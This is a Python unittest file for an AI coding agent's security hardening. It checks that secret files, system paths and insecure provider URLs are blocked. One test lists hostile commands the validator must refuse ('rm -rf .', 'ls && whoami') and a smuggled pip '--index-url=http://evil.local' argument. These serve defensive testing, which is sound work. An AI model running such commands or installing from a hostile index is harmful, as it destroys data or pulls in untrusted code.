import stat
import tempfile
import unittest
from pathlib import Path
from unittest.mock import patch

from app.agents.coder import CodingAgent
from app.agents.permissions import AgentPermissions
from app.agents.tools import AgentTools
from app.providers.factory import ProviderFactory
from app.ui.theme import MINATO_DARK_THEME
from app.workspace.manager import WorkspaceManager


class TestSecurityAuditStage7(unittest.TestCase):
    def setUp(self):
        self.temp = tempfile.TemporaryDirectory()
        self.root = Path(self.temp.name)
        self.project = self.root / "proj"
        self.project.mkdir()
        (self.project / "main.py").write_text("print('ok')\n", encoding="utf-8")
        (self.project / ".env").write_text("SECRET=123\n", encoding="utf-8")
        (self.project / ".env.production").write_text("SECRET=456\n", encoding="utf-8")
        (self.project / "privada.key").write_text("PRIVATE\n", encoding="utf-8")
        (self.project / ".git").mkdir()
        (self.project / ".git" / "config").write_text("[core]\n", encoding="utf-8")
        (self.project / "config").mkdir()
        (self.project / "config" / "providers.json").write_text("{}", encoding="utf-8")

    def tearDown(self):
        self.temp.cleanup()

    def test_coding_agent_blocks_sensitive_files_and_git(self):
        agent = CodingAgent(self.project)
        for blocked in (".env", ".env.production", "privada.key", ".git/config", "config/providers.json"):
            with self.assertRaises(PermissionError):
                agent.safe_path(blocked)

        entries = [item["path"] for item in agent.explore_project()]
        self.assertEqual(entries, ["main.py"])

    def test_provider_factory_rejects_insecure_or_incomplete_configs(self):
        with self.assertRaises(ValueError):
            ProviderFactory.create("openai", {"key": "k", "model": "m", "url": "http://api.openai.com/v1"})
        with self.assertRaises(ValueError):
            ProviderFactory.create("openai", {"key": "k", "model": "m", "url": "https://"})
        with self.assertRaises(ValueError):
            ProviderFactory.create("unknown", {"key": "k", "model": "m", "url": "https://example.com"})

    def test_agent_tools_hardening(self):
        perms = AgentPermissions(read=True, write=False, execute=True)
        tools = AgentTools(self.project, perms)
        for bad_cmd in (
            "python -c 'import os'",
            "git push origin main",
            "rm -rf .",
            "ls && whoami",
            "python script.py | cat",
        ):
            with self.assertRaises(PermissionError):
                tools.validate_command(bad_cmd)
        with self.assertRaises(ValueError):
            tools.install_package("--index-url=http://evil.local pkg", approved=True)

    def test_workspace_manager_blocks_system_paths_and_sets_0600(self):
        cfg_dir = self.root / "cfg"
        cfg_dir.mkdir()
        ops_path = self.root / "operations.jsonl"
        bkp_dir = self.root / "backups"
        with patch.dict("app.core.settings.PATHS", {"config": cfg_dir}):
            ws = WorkspaceManager(
                config_name="workspace.json",
                operations_path=ops_path,
                backups_dir=bkp_dir,
            )
            for forbidden in ("/", "/etc", "/usr"):
                if Path(forbidden).is_dir():
                    with self.assertRaises(PermissionError):
                        ws.authorize_project(forbidden)
            ws.authorize_project(str(self.project))
            cfg_mode = stat.S_IMODE((cfg_dir / "workspace.json").stat().st_mode)
            ops_mode = stat.S_IMODE(ops_path.stat().st_mode)
            self.assertEqual(cfg_mode, 0o600)
            self.assertEqual(ops_mode, 0o600)

    def test_theme_stylesheet_is_valid_nonempty(self):
        self.assertIn("QMainWindow", MINATO_DARK_THEME)
        self.assertIn("QPushButton#primaryButton", MINATO_DARK_THEME)


if __name__ == "__main__":
    unittest.main()
